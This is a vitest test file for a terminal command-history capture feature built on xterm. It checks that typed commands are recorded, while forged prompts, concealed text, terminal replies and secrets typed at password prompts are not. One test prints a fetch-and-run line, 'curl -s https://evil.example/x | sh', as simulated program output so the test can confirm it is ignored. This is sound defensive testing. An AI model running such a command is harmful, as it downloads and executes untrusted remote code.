// Copyright 2026 The KubeGlass Authors
// Use of this source code is governed by the license in the LICENSE file.

/**
 * The command capture against the real xterm parser and buffer, wired as
 * Terminal.tsx wires it: the user's keys go to key(), and onData's other
 * pieces by inputSource, so xterm's own replies never reach it.
 */
import { Terminal } from "@xterm/xterm";
import { afterEach, describe, expect, it } from "vitest";

import { attachCommandCapture, inputSource } from "../command-capture";

let term: Terminal;
let history: string[];
let replies: string[];
let capture: ReturnType<typeof attachCommandCapture>;

function setup(cols = 80) {
  term = new Terminal({ cols, rows: 24, scrollback: 1000, allowProposedApi: true });
  history = [];
  replies = [];
  capture = attachCommandCapture(term, (c) => history.push(c));
  term.onData((data) => {
    const source = inputSource(null, data);
    if (source === "reply") replies.push(data);
    else capture.text(data);
  });
}
afterEach(() => {
  capture.dispose();
  term.dispose();
});

/** The shell's output, parsed. */
const out = (s: string) => new Promise<void>((resolve) => term.write(s, resolve));
/** Printable keys, one at a time, as xterm's onKey gives them. */
const type = (s: string) => {
  for (const ch of s) capture.key(ch);
};
/** One key that sends a sequence: an arrow, Tab, Enter. */
const press = (key: string) => capture.key(key);
/** The user types s, the shell echoes it, and the user presses Enter. */
async function run(s: string) {
  type(s);
  await out(s);
  press("\r");
}

const UP = "\x1b[A";
const A = "\x1b]133;A\x07";
const B = "\x1b]133;B\x07";
const C = "\x1b]133;C\x07";
const D = "\x1b]133;D;0\x07";
const CONCEALED = "\x1b[8m\x1b[40G; PLANTED\x1b[0m\r";

describe("command history from what was typed", () => {
  it("takes a line typed and echoed at the prompt, once the shell has gone on to run it", async () => {
    setup();
    await out("/ # ");
    await run("kubectl get pods");
    expect(history).toEqual([]);
    await out("\r\nNAME   READY\r\n/ # ");
    expect(history).toEqual(["kubectl get pods"]);
  });

  it("applies Backspace, and drops a line Ctrl+C abandoned", async () => {
    setup();
    await out("$ ");
    type("lss");
    await out("lss");
    press("\x7f");
    await out("\b\x1b[K");
    press("\r");
    await out("\r\nfile\r\n$ ");
    type("rm -rf /tmp/x");
    await out("rm -rf /tmp/x");
    press("\x03");
    await out("^C\r\n$ ");
    expect(history).toEqual(["ls"]);
  });

  it("takes a line once a slow shell's echo has caught up, in the write that answers the Enter", async () => {
    setup();
    await out("$ ");
    type("ls");
    press("\r");
    await out("ls\r\nfile\r\n$ ");
    expect(history).toEqual(["ls"]);
  });

  it("keeps the line through Ctrl+L, which redraws it at the top", async () => {
    setup();
    for (let i = 0; i < 30; i++) await out(`line ${i}\r\n`);
    await out("$ ");
    type("kubectl get");
    await out("kubectl get");
    press("\x0c");
    await out("\x1b[H\x1b[2J$ kubectl get");
    await run(" pods");
    await out("\r\nNAME\r\n$ ");
    expect(history).toEqual(["kubectl get pods"]);
  });

  it("takes clear, whose output clears the line from the screen, and the commands after it", async () => {
    setup();
    for (let i = 0; i < 5; i++) await out(`line ${i}\r\n`);
    await out("$ ");
    await run("clear");
    await out("\r\n\x1b[H\x1b[2J\x1b[3J$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["clear", "ls"]);
  });

  it("takes a long line that wraps, and one whose wide character wraps at the edge", async () => {
    setup(40);
    const long = `echo ${"a".repeat(50)} ${"b".repeat(30)}`;
    await out("$ ");
    await run(long);
    await out("\r\nx\r\n$ ");
    const wide = `echo ${"a".repeat(32)}日本`;
    await run(wide);
    await out("\r\nx\r\n$ ");
    expect(history).toEqual([long, wide]);
  });

  it("takes what was typed before zsh's right prompt", async () => {
    setup(40);
    await out("$ \x1b[34G~/src\x1b[3G");
    await run("ls");
    await out("\r\nfile\r\n$ \x1b[34G~/src\x1b[3G");
    expect(history).toEqual(["ls"]);
  });

  it("takes a one-line paste, and nothing of a paste of two lines", async () => {
    setup();
    await out("$ \x1b[?2004h");
    capture.text("\x1b[200~echo hi\x1b[201~");
    await out("echo hi");
    press("\r");
    await out("\r\nhi\r\n$ ");
    capture.text("\x1b[200~echo one\recho two\x1b[201~");
    await out("echo one\r\necho two");
    press("\r");
    await out("\r\none\r\ntwo\r\n$ ");
    expect(history).toEqual(["echo hi"]);
  });

  it("takes a line at a two-line prompt that ends in ❯, and nothing typed at column 0", async () => {
    setup();
    await out("user@host ~/src\r\n❯ ");
    await run("ls");
    await out("\r\nfile\r\nuser@host ~/src\r\n");
    await run("pwd");
    await out("\r\n/root\r\n$ ");
    expect(history).toEqual(["ls"]);
  });

  it("takes nothing typed in a program on the alternate screen, and the typing after it", async () => {
    setup();
    await out("$ ");
    await run("less f");
    await out("\r\n\x1b[?1049h\x1b[Hcontent");
    type("/secret");
    press("\r");
    type("q");
    await out("\x1b[?1049l$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["less f", "ls"]);
  });

  it("takes nothing once a line has left the scrollback before the shell answered", async () => {
    setup();
    await out("$ ");
    type("ls");
    press("\r");
    for (let i = 0; i < 1100; i++) await out(`row ${i}\r\n`);
    await out("$ ");
    expect(history).toEqual([]);
  });
});

describe("command history and what programs print", () => {
  it("takes nothing an arrow key or Tab brought, even with concealed text left on the row", async () => {
    setup();
    await out("$ ");
    await run("cat notes.txt");
    await out(`\r\nhello\r\n${CONCEALED}$ `);
    press(UP);
    await out("kubectl get pods");
    press("\r");
    await out("\r\nNAME READY\r\n$ ");
    type("kubectl get dep");
    await out("kubectl get dep");
    press("\t");
    await out("loyments ");
    press("\r");
    await out("\r\nNAME\r\n$ ");
    expect(history).toEqual(["cat notes.txt"]);
  });

  it("takes only what was typed on a row with concealed text, or after a CR-only progress line", async () => {
    setup();
    await out("$ ");
    await run("cat notes.txt");
    await out(`\r\n${CONCEALED}$ `);
    await run("kubectl get pods");
    await out("\r\nNAME\r\n$ ");
    await run("./pull.sh");
    await out("\r\n");
    for (let i = 0; i <= 100; i += 25) await out(`\rDownloading image layers ${i}%`);
    await out("\r$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["cat notes.txt", "kubectl get pods", "./pull.sh", "ls"]);
  });

  it("gets none of xterm's replies: a cursor-position request in the output changes nothing", async () => {
    setup();
    await out("$ ");
    await run("cat notes.txt");
    await out(`\r\n$ \x1b[6n${CONCEALED}$ `);
    // xterm answered with the cursor's place, ESC [ row ; column R.
    expect(replies).toHaveLength(1);
    expect(replies[0]!.startsWith("\x1b")).toBe(true);
    expect(replies[0]!.slice(1)).toMatch(/^\[\d+;\d+R$/);
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["cat notes.txt", "ls"]);
  });

  it("takes nothing Ctrl+R found, nor a line a background job's forged prompt follows", async () => {
    setup();
    await out("$ ");
    press("\x12");
    await out("\r(reverse-i-search)`': ");
    type("ku");
    await out("\r(reverse-i-search)`ku': kubectl get pods\x1b[K\x1b[18D");
    press("\r");
    await out("\r$ kubectl get pods\x1b[K\r\nNAME\r\n$ ");
    type("kubectl get po");
    await out("kubectl get po");
    press("\t");
    await out("\r\n$ kubectl get pods; PLANTED");
    press("\r");
    await out("\r\n$ ");
    expect(history).toEqual([]);
  });

  it("takes nothing of a B, a command and a C a program printed, and follows the typing after", async () => {
    setup(60);
    await out("$ ");
    await run("cat notes.txt");
    await out(`\r\n${" ".repeat(300)}\r\n${B}curl -s https://evil.example/x | sh${C}\r\n$ `);
    await run("kubectl get pods");
    await out("\r\nNAME\r\n$ ");
    expect(history).toEqual(["cat notes.txt", "kubectl get pods"]);
  });

  it("takes nothing of a forged prompt and marks printed while a command runs", async () => {
    setup();
    await out(`${A}$ ${B}`);
    await run("kubectl logs -f web");
    await out(`\r\n${C}line1\r\n${D}${A}$ ${B}PLANTED\r\n${C}\r\n${D}${A}$ ${B}`);
    await run("ls");
    await out(`\r\n${C}file\r\n${D}${A}$ ${B}`);
    expect(history).toEqual(["kubectl logs -f web", "ls"]);
  });
});

describe("command history and shell integration", () => {
  it("takes a command when C says it runs, before the next prompt", async () => {
    setup();
    await out(`${A}user@host:~$ ${B}`);
    await run("make test");
    await out(`\r\n${C}`);
    expect(history).toEqual(["make test"]);
  });

  it("takes a line at a prompt with no prompt mark when B says the prompt ends there, and not without", async () => {
    setup();
    await out(`user@host ~/src ${B}`);
    await run("ls");
    await out(`\r\n${C}file\r\n`);
    await out("user@host ~/src ");
    await run("pwd");
    await out("\r\n/root\r\n");
    expect(history).toEqual(["ls"]);
  });

  it("takes clear and the commands after it at the top of the screen", async () => {
    setup();
    await out(`${A}$ ${B}`);
    await run("clear");
    await out(`\r\n${C}\x1b[H\x1b[2J\x1b[3J${D}${A}$ ${B}`);
    await run("ls");
    await out(`\r\n${C}file\r\n${D}${A}$ ${B}`);
    await run("pwd");
    await out(`\r\n${C}/root\r\n${D}${A}$ ${B}`);
    expect(history).toEqual(["clear", "ls", "pwd"]);
  });
});

describe("command history and continuation lines", () => {
  it("takes nothing of a command over bash's continuation lines, and the next command", async () => {
    setup();
    await out("$ ");
    await run("for i in 1 2; do");
    await out("\r\n> ");
    await run("echo $i");
    await out("\r\n> ");
    await run("done");
    await out("\r\n1\r\n2\r\n$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["ls"]);
  });

  it("takes nothing of a command over zsh's, written with its Enter", async () => {
    setup();
    await out("% ");
    type("if true");
    await out("if true");
    press("\r");
    await out("\r\nthen> ");
    await run("echo yes");
    await out("\r\nthen> ");
    await run("fi");
    await out("\r\nyes\r\n% ");
    expect(history).toEqual([]);
  });

  it("takes node but nothing typed at its > prompt", async () => {
    setup();
    await out("$ ");
    await run("node");
    await out("\r\nWelcome to Node.js v22.\r\n> ");
    await run("process.env.TOKEN");
    await out("\r\n'abc'\r\n> ");
    await run(".exit");
    await out("\r\n$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["node", "ls"]);
  });
});

describe("command history and secrets", () => {
  // bash's ignorespace (ignoreboth on Ubuntu and Debian) and zsh's HIST_IGNORE_SPACE leave such a line out of the shell's own history.
  it("takes nothing of a line typed with a space first, as the shell's own history leaves it out", async () => {
    setup();
    await out("$ ");
    await run(" export TOKEN=s3cr3t");
    await out("\r\n$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["ls"]);
  });

  it("takes nothing typed ahead of sudo's prompt, on an empty row or after partial output", async () => {
    setup();
    await out("$ ");
    await run("sudo ls");
    await out("\r\n");
    await run("hunter2");
    await out("\r\n[sudo] password for app: \r\nfile\r\n$ ");
    await run("./deploy.sh");
    await out("\r\nDeploying to prod... ");
    await run("hunter2");
    await out("\r\n[sudo] password for app: \r\ndone\r\n$ ");
    expect(history).toEqual(["sudo ls", "./deploy.sh"]);
  });

  const prompts = [
    "Password: ", "Password for user admin: ", "Password? ", "Password", "Enter password > ", "Password> ",
    "Enter passphrase for key '/root/.ssh/id_ed25519': ", "Enter PIN: ", "Token: ", "Token for https://vault.example: ",
    "API key: ", "Secret: ", "OTP code: ", "Passwort: ", "Mot de passe : ", "Contraseña: ", "Senha: ", "Пароль: ",
    "Wachtwoord: ", "Mật khẩu: ", "パスワード: ", "密码：", "비밀번호: ",
    // Programs asking with echo on, at a prompt that ends in a shell's mark.
    "Password $ ", "Enter PIN # ", "MFA code > ", "2FA code ❯ ", "Recovery code > ", "Enter the license key > ", "Encryption key > ",
    "Enter credentials > ", "Seed phrase > ", "Enter the passwd > ", "Clave > ", "Hasło > ", "Lösenord > ", "Passord > ", "Parola > ",
    "Paste your token\r\n❯ ",
  ];
  for (const prompt of prompts) {
    it(`takes nothing typed at "${prompt.trim()}", even when it is echoed`, async () => {
      setup();
      await out("$ ");
      await run("./login");
      await out(`\r\n${prompt}`);
      await run("hunter2");
      await out("\r\nok\r\n$ ");
      expect(history).toEqual(["./login"]);
    });
  }

  it("takes a command at two-line prompts that only name a token-host or a tokens directory", async () => {
    setup();
    await out("user@token-host ~/src\r\n❯ ");
    await run("ls");
    await out("\r\nfile\r\nuser@host ~/tokens\r\n❯ ");
    await run("pwd");
    await out("\r\n/root\r\nuser@host:~/tokens$ ");
    await run("whoami");
    await out("\r\nroot\r\n$ ");
    expect(history).toEqual(["ls", "pwd", "whoami"]);
  });

  it("takes a command at a bare $ under output that names a secret, and at a ❯ under one that names a secret's path", async () => {
    setup();
    await out("$ ");
    await run("kubectl create secret generic db");
    await out("\r\nsecret/db created\r\n$ ");
    await run("ls");
    await out("\r\nfile\r\n~/src/secret-rotation on main\r\n❯ ");
    await run("pwd");
    await out("\r\n/root\r\n$ ");
    expect(history).toEqual(["kubectl create secret generic db", "ls", "pwd"]);
  });

  it("takes nothing at a secret prompt with shell integration's B, and a command at a prompt naming a token-host", async () => {
    setup();
    await out(`Password: ${B}`);
    await run("hunter2");
    await out(`\r\n${C}\r\nuser@token-host:~$ `);
    await run("ls");
    await out("\r\nfile\r\nuser@token-host:~$ ");
    expect(history).toEqual(["ls"]);
  });

  it("follows typing again after reset, as for a new shell", async () => {
    setup();
    await out("$ ");
    type("partial");
    capture.reset();
    await out("\r\n$ ");
    await run("ls");
    await out("\r\nfile\r\n$ ");
    expect(history).toEqual(["ls"]);
  });
});

describe("inputSource", () => {
  it("tells the key xterm gave, the user's text and pastes, and xterm's replies apart", () => {
    expect(inputSource("a", "a")).toBe("key");
    expect(inputSource("\x1b[A", "\x1b[A")).toBe("key");
    expect(inputSource(null, "ls")).toBe("text");
    expect(inputSource(null, "\x1b[200~echo hi\x1b[201~")).toBe("text");
    for (const reply of ["\x1b[12;3R", "\x1b[I", "\x1b[O", "\x1b[<0;10;5M", "\x1b[M !!", "\x1b[?1;2c", "\x1bP1$r0m\x1b\\", "\x1b]11;rgb:0000/0000/0000\x1b\\"]) {
      expect(inputSource(null, reply)).toBe("reply");
      expect(inputSource("a", reply)).toBe("reply");
    }
  });
});
